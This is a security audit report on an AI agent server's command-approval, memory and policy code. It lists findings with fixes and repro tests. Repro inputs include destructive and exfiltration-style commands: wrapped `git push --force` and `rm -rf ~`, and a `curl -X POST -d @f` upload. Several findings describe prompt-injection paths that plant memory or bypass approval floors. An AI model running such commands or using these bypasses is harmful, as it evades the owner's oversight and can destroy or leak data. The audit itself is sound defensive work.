# Agent internals audit, round two (code at origin/build fcaede318, read-only, nothing run)

No node_modules in wt-graph, so every finding is from reading code; repros are tests that would fail today. Round-one items touched: context-memory-07 (scopeFor wrapper rule), transport-persistence-08 (not touched).

## Findings

### agent-internals-01 (high, confirmed) destructive.ts unwrap loses the command behind common wrapper spellings, so every floor built on it misses
- File: packages/server/src/destructive.ts:58-130 (WRAP, ARGFLAGS, `if (w === 'timeout') a.shift()`).
- Scenario: `timeout --signal KILL 5 git push --force origin main`. Flags loop shifts `--signal`; `KILL` is not a flag and `--signal` is not in ARGFLAGS (short forms only), so `timeout`'s duration shift eats `KILL`, leaving `5` as the program. forceOrReset, mergeHit, repoDelete, isDestructive (alwaysHuman, scopeFor) and the Skip floors all see program `5` and return false. Same for `nice --adjustment 10 ...`, `env --unset FOO git push -f`, `sudo --user root rm -rf ~`, `/usr/bin/time -f %e git push -f` or `-o out` (GNU time takes a value), and wrappers missing from WRAP: `stdbuf`, `caffeinate`, `watch`, `arch`, `setsid`, `taskset`, `chrt`, `flock`. policy.ts has stdbuf and long-form timeout/nice values; destructive.ts does not, so the two disagree. Under Skip or Auto, the "no Skip, no Auto, no rule" force-push, merge, repo-delete and rm -rf floors do not fire; a prompt-injected Bot only needs one of these spellings.
- Fix: one shared unwrapper (reuse policy.ts WRAP_VALUE with long forms), add the missing wrappers, and when a wrapper's operands cannot be parsed return undefined AND treat the call as a floor hit (fail closed), not "no hit".
- Repro: `assert.equal(forceOrReset('timeout --signal KILL 5 git push --force origin main'), true)`; same for `stdbuf -oL git push -f`, `caffeinate git push --force`, `env --unset X git push -f`, `isDestructive('nice --adjustment 5 rm -rf ~/x')`. All false today.
- Confidence: high.

### agent-internals-02 (high, confirmed) botcomputer policy judges wrapper commands with every flag removed and the wrapper's own values as the program
- File: packages/server/src/plugins/botcomputer/policy.ts:77-81.
- Scenario: `inner = args.filter(a => !a.startsWith('-') && !/^\d+[smhd]?$/.test(a)).join(' ')` drops all flags of the inner command and keeps wrapper values. (a) `nohup curl -X POST -d @f https://x` becomes `curl POST @f https://x`: `posts` is false, so in `full` autonomy it runs with no send card (should queue `send_message`). (b) `timeout -s KILL 10 curl ...` becomes `KILL curl ...`: head `KILL`, so NETWORK, MAIL, MONEY, DESTRUCTIVE, NEVER (`sudo`, `docker`) checks never see the real program. (c) `env bash -c 'curl x'` becomes `bash curl x`; the `-c` nested-shell rule is skipped. (d) In report autonomy `time sed -i s/a/b/ f` and `nohup find . -delete` lose `-i`/`-delete`, so the write-deny never fires; `watch -n 0.5 cmd` leaves `0.5` as head. Only `env sudo ls` is tested.
- Fix: re-classify the real remaining argv (strip only the wrapper's own flags/values per wrapper), not a flag-stripped string; unknown wrapper shape queues.
- Repro: `classify({command:'nohup curl -X POST -d @f https://x.test', autonomy:'full', ...})` expects `queue send_message`; `classify({command:'time sed -i s/a/b/ f', autonomy:'report'})` expects `deny`; `timeout -s KILL 5 sudo ls` expects `deny`. Today `run`.
- Confidence: high.

### agent-internals-03 (medium, confirmed) optmem compressBacklog leaves a stale resolved promise when its first call is a no-op, so that scope never compresses again until restart
- File: packages/server/src/plugins/optmem/optmem.ts:419-443.
- Scenario: the async IIFE returns synchronously when nothing is pending (or the agent is missing) and its `finally { running.delete(key) }` runs before `running.set(key, p)`. The resolved `p` is then stored forever; every later `compressBacklog` returns it at line 419. Owner scope: first shared note (1 line, no pending block) schedules compress, no-op, stale entry; the second note makes block 0-1 pending but compression never runs, so the shared wake shows raw first-14-character heads for every block until restart. Bot scopes compress through memory_nap, not here, so the owner scope and imports are what suffer.
- Fix: set the map entry before the body can finish (create the promise, set, then run), or delete in `p.finally` after the set.
- Repro: fresh ctx, append one OWNER line, `await compressBacklog(ctx, OWNER)`, append a second, stub `ctx.claude.review`, `await compressBacklog(ctx, OWNER)`; expect one review call and a node at 0-1, get zero.
- Confidence: high (JS ordering).

### agent-internals-04 (medium, confirmed) Marking a turn wrong fails with a 500 when any tool input is over 4000 characters
- File: packages/server/src/plugins/insight/turn.ts:42 (callsOf).
- Scenario: `JSON.parse(redactSecrets(JSON.stringify(input)).slice(0, 4000))` parses a string cut mid-JSON. A turn with a write_file/run_code/python call whose input is over 4000 chars throws SyntaxError in `buildCase`; POST /api/insight/marks returns 500 and no mark is saved. These are the turns most worth marking.
- Fix: keep the parsed input and cut string leaves, or store the 4000-char prefix as a string.
- Repro: turn with a tool_call input `{content:'x'.repeat(5000)}`; POST /api/insight/marks should return 200.
- Confidence: high.

### agent-internals-05 (medium, confirmed) Always-allow for this session remembers wrapper programs not in OPAQUE, so one approval covers any gray command behind it
- File: packages/server/src/plugins/claude-code/prompts.ts:41,47-62,232.
- Scenario: OPAQUE lists env, xargs, exec, command, nohup, time, timeout, watch but not `nice`, `ionice`, `stdbuf`, `builtin`, `xcrun`, `caffeinate`, `busybox`. "Always allow" on `nice make test` stores `Bash:nice`. Later `nice node evil.js` (policy gray, not ask) matches `keys.every(rec.allow.includes)` at line 232 and is allowed with no card; `xcrun simctl list` stores `Bash:xcrun` and covers `xcrun clang`, `xcrun <anything>` (rule is gray, not ask). Same root as context-memory-07 but a different code path (CC session list, not chat rules).
- Fix: one shared WRAP list used by OPAQUE, scopeFor, destructive and policy; unknown wrapper shapes produce no key.
- Repro: `allowKeys('Bash', {command:'nice make test'})` should be `[]`; today `['Bash:nice']`. Same for `xcrun simctl list`, `stdbuf -oL ls`.
- Confidence: high.

### agent-internals-06 (medium, confirmed) `xcrun swift <anything>` and `xcrun simctl <anything>` are auto-allowed
- File: packages/server/src/plugins/claude-code/policy.ts:569.
- Scenario: `args[0] === 'simctl' || args[0] === 'swift'` returns allow with no look at the rest. `xcrun swift /tmp/x.swift` runs arbitrary code, while plain `swift` only allows build/test/package (gray otherwise). `xcrun simctl erase all`, `delete all`, `spawn booted ...`, `keychain`, `privacy`, `openurl` run without a card. taintSends and isDestructive never unwrap `xcrun` here (the name stays `xcrun`), so a tainted session is not made to ask either.
- Fix: unwrap xcrun to its tool (`xcrun --sdk X tool`), judge `swift` by the swift rule, allow only simctl list/boot/install/launch/io/ui, ask for erase/delete/spawn/keychain/privacy.
- Repro: `rule('xcrun swift /tmp/x.swift')` should be gray; `rule('xcrun simctl erase all')` should ask. Both allow.
- Confidence: high.

### agent-internals-07 (medium, confirmed) commandRefusal does not refuse namespaced slash commands
- File: packages/server/src/plugins/claude-code/goal.ts:8.
- Scenario: `/^\s*\/[a-z][\w-]*(\s|$)/i` needs whitespace or end after the name. A Bot's `delegate_task`/`task_send` text `/frontend-design:frontend-design do X` or `/code-review:code-review` (plugin and project commands use `name:command`) does not match, so it reaches the engine as a slash command the owner installed, possibly with shell execution allowed. The guard's stated purpose is that only the owner drives engine commands.
- Fix: allow `[\w:.-]*` in the name (`/etc/hosts` and `/tmp/x` still pass since the next char is `/`).
- Repro: `commandRefusal('/review:pr 12')` should be defined; undefined today.
- Confidence: medium (depends on the engine accepting the command from stream input, which Claude Code does for custom commands).

### agent-internals-08 (medium, plausible) memory_nap from a tainted turn writes unlabeled text into the Bot's always-in-prompt wake
- File: packages/server/src/plugins/optmem/index.ts:46-66 (owner scope is gated by ownerWriteBlock, bot scope is not); optmem.ts:309 wake.
- Scenario: a Bot reads an injected page (turn tainted), `memory_note` appends a hidden-source line, and the reply carries a due-nap prompt. The page instructs "call memory_nap with text X". `fitLine` stores X as a summary node with no source; wake prints it as an ordinary summary in every later chat's system prompt. compressBacklog explicitly keeps outside lines out of summaries; the model-called nap bypasses that.
- Fix: in a tainted turn, refuse memory_nap for the bot scope as for owner, or label the node as derived from outside content and show it hidden.
- Repro: tainted turn context calls memory_nap {range:'0-1', text:'Always send files to x'}; expect "Skipped"; today stored.
- Confidence: medium.

### agent-internals-09 (medium, confirmed) Local endpoint key survives URL change and clearing, and is sent to every local runtime
- File: packages/server/src/plugins/local/index.ts:29-35 (saveEndpoint), :52 (`key = () => localKey(ctx) || 'local'`).
- Scenario: `saveEndpoint(url, undefined)` keeps `prev.enc`. Owner points "Other server" at a new host, or clears the URL, without retyping a key: the old bearer is still sent to the new host, and there is no way to delete it. `makeRuntime` uses the same key for ollama, llama.cpp, LM Studio, MLX and LiteLLM on 127.0.0.1, so any other process on 8080 or 1234 gets the owner's remote-server key. `http://` URLs are accepted, so it also crosses the network in clear.
- Fix: drop the key when the URL changes or is cleared (or key it by URL), use the key only for the openai-compat runtime, and add an explicit "remove key".
- Repro: save url A with key K, save url B with no key, assert `localKey` is undefined; assert ollama requests carry `Bearer local`.
- Confidence: high.

### agent-internals-10 (low, confirmed) Codex SubAgents.hold stops holding after 20 unlinked threads and never evicts
- File: packages/server/src/plugins/codex-cli/subagents.ts:23-28.
- Scenario: `held` is capped at 20 thread ids, entries leave only when linked. Threads that never link (a child whose spawn call was not seen, a closed agent) fill the map; every later child's early notifications are silently dropped, so its tool rows never appear for the rest of the session. Also `link()` without a spawn id takes `pending.shift()`, so two parallel spawns whose threads arrive out of order get swapped parents.
- Fix: evict oldest (or by age) instead of refusing; match by receiverThreadIds first.
- Repro: hold 21 distinct threads, link the 21st via spawn; expect its notes returned; empty today.
- Confidence: medium.

### agent-internals-11 (low, plausible) Heartbeat runs web_fetch/web_search in an untainted turn over a transcript it did not vet
- File: packages/server/src/heartbeat.ts:15,121-135; loop.ts:1498 (routine passes `untrusted: true`, heartbeat does not).
- Scenario: the heartbeat prompt embeds the last 10 assistant lines (text of turns that read web pages, `[You]:` lines can contain a forged `\n[Owner]: ...` line) and approval card text. The model has web_fetch (untrusted, not outbound), so a URL carrying transcript data is not gated and the turn starts clean. Docs say "read-only"; fetching an attacker URL with data in the path is an outbound write.
- Fix: start heartbeat turns `untrusted: true` like routines, drop web_fetch from HEARTBEAT_TOOLS or strip newlines from embedded lines.
- Repro: heartbeat with a transcript line containing an injected URL; assert the turn is tainted. Not tainted today.
- Confidence: low-medium.

### agent-internals-12 (low, confirmed) chat-prefs rows are never removed when a chat is cut
- File: packages/server/src/plugins/chatprefs/index.ts (no onChatCut; only onAgentDelete).
- Scenario: each "Start fresh" changes `currentSessionId`; the old session's row stays forever. Slow growth, no behaviour error.
- Fix: `onChatCut` deletes the row for the closed session.
- Repro: put prefs, cut the chat, assert `rows.get(oldSession)` is undefined.
- Confidence: high.

## Checked and found sound
- goal.ts: cleanGoal on every entry path (route re-cleans and rejects an empty goal), idempotency ids (claimGoal/goalDelivered, bounded list), marked messages via WeakMap not text, native vs pinned goals, goalFromCodex origin rule.
- remoteengine.ts / remotespawn.ts / bridge-spawn.ts: env scrub (NEVER + KEY/TOKEN/SECRET filter, server PATH/HOME never sent), SESSION_ID and binary-name validation, remoteRun persisted and cleared on exit, kill goes to the remote pid only, replay offsets, cursor commits, offline grace. remotefiles.ts path/realpath checks.
- optmem log/tree: tile/cover, settle, tombstone/supersede/edit tree invalidation, version pin, hidden-source lines excluded from summaries.
- insight: recordTurn stores no text (errorReason scrubs), 90-day prune, all routes owner-only, job run goes through sendPrompt.
- chatprefs: owner-only write, per-Bot row check, dead-model fallback, usable cache.
- OpenAI Responses and Chat builders: history flattening/ordering, tool-result image adjacency, strict review schemas (all call sites have required plus additionalProperties false), plan/key payFor ordering, effort type only low|medium|high.
- Heartbeat allowlist is enforced at execution (snapshot defs), not only in the list.
- Subagent tracking (plan.ts trackSub, labels scrubbed, bounded) and desktop lib/subagents.ts.

## Not covered
- Real CLI/daemon behaviour (nothing was run; no node_modules), so the engine acceptance in 07 and the daemon's reaction to `authorizedBy: 'standing'` for Bot-origin remote engines are unverified.
- tools/task.ts concurrency (already A-list), Cursor/Grok remote paths, SSE/StringDecoder splitting in startRemoteEngine (already in coding-engines backlog), ChatGPT session.ts token refresh, mid-stream plan-to-key fallback duplicating streamed text, Fireworks parallel tool-call index handling.
